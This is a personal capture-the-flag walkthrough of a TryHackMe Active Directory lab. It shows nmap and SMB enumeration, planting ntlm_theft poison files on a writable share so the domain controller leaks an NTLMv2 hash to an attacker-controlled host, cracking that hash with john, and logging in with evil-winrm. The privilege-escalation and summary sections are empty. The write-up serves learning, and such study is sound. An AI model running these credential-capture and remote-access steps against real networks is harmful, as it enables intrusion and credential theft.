# Attacktive Directory
- Platform:  THM
- Link: [https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/take](https://tryhackme.com/room/resetui)
- OS:  
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=thm.corp
IP=10.113.181.188
USER=
PASS=

## Enumeration 

### Basic Nmap

```
nmap -p53,464,593,3268,49671,49675,49694,49700 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-29 17:00 +0800
Nmap scan report for 10.113.181.188
Host is up (0.21s latency).

PORT      STATE SERVICE    VERSION
53/tcp    open  domain     Simple DNS Plus
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http Microsoft Windows RPC over HTTP 1.0
3268/tcp  open  ldap       Microsoft Windows Active Directory LDAP (Domain: thm.corp, Site: Default-First-Site-Name)
49671/tcp open  ncacn_http Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc      Microsoft Windows RPC
49694/tcp open  msrpc      Microsoft Windows RPC
49700/tcp open  msrpc      Microsoft Windows RPC
Service Info: Host: HAYSTACK; OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 69.93 seconds

```

### First **breakthrough**

```
nxc smb $IP -u 'guest' -p '' --shares 
SMB         10.113.181.188  445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                         
SMB         10.113.181.188  445    HAYSTACK         [+] thm.corp\guest: 
SMB         10.113.181.188  445    HAYSTACK         [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.113.181.188  445    HAYSTACK         [*] Enumerated shares
SMB         10.113.181.188  445    HAYSTACK         Share           Permissions     Remark
SMB         10.113.181.188  445    HAYSTACK         -----           -----------     ------
SMB         10.113.181.188  445    HAYSTACK         ADMIN$                          Remote Admin
SMB         10.113.181.188  445    HAYSTACK         C$                              Default share
SMB         10.113.181.188  445    HAYSTACK         Data            `READ,WRITE`      
SMB         10.113.181.188  445    HAYSTACK         IPC$            READ            Remote IPC
SMB         10.113.181.188  445    HAYSTACK         NETLOGON                        Logon server share 
SMB         10.113.181.188  445    HAYSTACK         SYSVOL                          Logon server share 

```

### responder poison

#### Generate the Posion Files

```
ntlm_theft.py --generate all --server 192.168.149.100 --filename anyname2

```

####  Put  `.lnk`、`scf`、`icon.url` until the responder catch something

```
[SMB] NTLMv2-SSP Hash     : AUTOMATE::THM:388d0ea8bdee0be7:91C2228F290A2BFB81F83156F0678913:0101000000000000006F6CD7B797DD011362136EE44C4A3C0000000002000800480059004B00550001001E00570049004E002D005700410032004700480031005500520036004100300004003400570049004E002D00570041003200470048003100550052003600410030002E00480059004B0055002E004C004F00430041004C0003001400480059004B0055002E004C004F00430041004C0005001400480059004B0055002E004C004F00430041004C0007000800006F6CD7B797DD01060004000200000008003000300000000000000001000000002000007CA005905DFEB8B1B2DF7E2E12FA1AED2F414732C1AA5B5DDAFD96DBDA1946D60A001000000000000000000000000000000000000900280063006900660073002F003100390032002E003100360038002E003100340039002E003100300030000000000000000000                                            
```

#### Crack the hash

```
cat hash_responder 
AUTOMATE::THM:388d0ea8bdee0be7:91C2228F290A2BFB81F83156F0678913:0101000000000000006F6CD7B797DD011362136EE44C4A3C0000000002000800480059004B00550001001E00570049004E002D005700410032004700480031005500520036004100300004003400570049004E002D00570041003200470048003100550052003600410030002E00480059004B0055002E004C004F00430041004C0003001400480059004B0055002E004C004F00430041004C0005001400480059004B0055002E004C004F00430041004C0007000800006F6CD7B797DD01060004000200000008003000300000000000000001000000002000007CA005905DFEB8B1B2DF7E2E12FA1AED2F414732C1AA5B5DDAFD96DBDA1946D60A001000000000000000000000000000000000000900280063006900660073002F003100390032002E003100360038002E003100340039002E003100300030000000000000000000
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Reset]
└─$ john hash_responder --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Passw0rd1        (AUTOMATE)     
1g 0:00:00:00 DONE (2026-12-29 17:26) 11.11g/s 3640Kp/s 3640Kc/s 3640KC/s 24782478..01diva
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```

DOMAIN=thm.corp
IP=10.113.181.188
USER=AUTOMATE
PASS=Passw0rd1


## Initial Access 

### First Flag

```
evil-winrm -i $IP -u "$USER" -p "$PASS"
                                        

*Evil-WinRM* PS C:\Users\automate\Documents> cd ..
*Evil-WinRM* PS C:\Users\automate> cd desktop
*Evil-WinRM* PS C:\Users\automate\desktop> ls


    Directory: C:\Users\automate\desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----        6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
-a----        6/16/2023   4:35 PM             31 user.txt




```

## Post Exploitation 

#### Emulate with Bloodhound

##### AS-Rep
![](assets/Pasted%20image%2020261229174058.png)

##### Kerbroasting


![](assets/Pasted%20image%2020261229174244.png)
## Privilege Escalation 




## Flags 
## Summary 
## References